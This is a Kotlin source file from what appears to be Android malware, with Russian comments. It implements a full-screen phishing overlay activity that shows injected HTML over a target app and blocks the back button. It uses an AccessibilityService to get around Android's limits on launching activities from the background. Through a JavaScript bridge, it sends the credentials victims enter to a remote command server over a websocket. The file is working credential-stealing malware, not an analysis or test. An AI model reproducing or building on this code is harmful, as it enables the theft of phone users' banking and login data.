package team159.cc.bg

import android.annotation.SuppressLint
import android.app.Activity
import android.content.Intent
import android.os.Bundle
import android.view.ViewGroup
import android.webkit.JavascriptInterface
import android.webkit.WebView
import team159.cc.App

/**
 * Полноэкранная активность фишинг-оверлея.
 * Запускается из PhishOverlayManager через startActivity (не требует SYSTEM_ALERT_WINDOW).
 * AccessibilityService обходит ограничение Android 10+ на запуск activity из фона.
 */
class PhishActivity : Activity() {

    private var webView: WebView? = null
    private var pkg = ""

    @SuppressLint("SetJavaScriptEnabled")
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        pkg = intent.getStringExtra(EXTRA_PKG) ?: ""
        loadContent()
    }

    override fun onNewIntent(intent: Intent) {
        super.onNewIntent(intent)
        pkg = intent.getStringExtra(EXTRA_PKG) ?: pkg
        loadContent()
    }

    @SuppressLint("SetJavaScriptEnabled")
    private fun loadContent() {
        val html = PhishOverlayManager.html
        if (html.isEmpty()) {
            finish()
            return
        }
        var wv = webView
        if (wv == null) {
            wv = WebView(this)
            wv.settings.javaScriptEnabled = true
            wv.settings.domStorageEnabled = true
            setContentView(wv)
            webView = wv
        }
        wv.removeJavascriptInterface("PhishBridge")
        wv.addJavascriptInterface(Bridge(pkg), "PhishBridge")
        wv.loadDataWithBaseURL(null, html, "text/html", "utf-8", null)
        PhishOverlayManager.onActivityShown(this, pkg)
    }

    override fun onBackPressed() {
        // Блокируем «назад» — только PhishBridge.done() или overlay_stop завершают экран
    }

    override fun onDestroy() {
        val wv = webView
        webView = null
        if (wv != null) {
            (wv.parent as? ViewGroup)?.removeView(wv)
            wv.destroy()
        }
        PhishOverlayManager.onActivityDestroyed()
        super.onDestroy()
    }

    inner class Bridge(private val targetPkg: String) {
        /** Вызывается из HTML: PhishBridge.done() — скрывает экран. */
        @JavascriptInterface
        fun done() {
            PhishOverlayManager.onActivityDone(this@PhishActivity, targetPkg)
            runOnUiThread { finish() }
        }

        /** Вызывается из HTML: PhishBridge.submit(jsonString) — шлёт данные на сервер. */
        @JavascriptInterface
        fun submit(dataJson: String) {
            val ws = (applicationContext as? App)?.wsClient ?: return
            ws.sendRaw(
                "{\"type\":\"event\",\"event\":\"phish_data\"," +
                "\"pkg\":\"${targetPkg.esc()}\",\"data\":$dataJson}"
            )
        }

        private fun String.esc() = replace("\\", "\\\\").replace("\"", "\\\"")
    }

    companion object {
        const val EXTRA_PKG = "phish_pkg"
    }
}
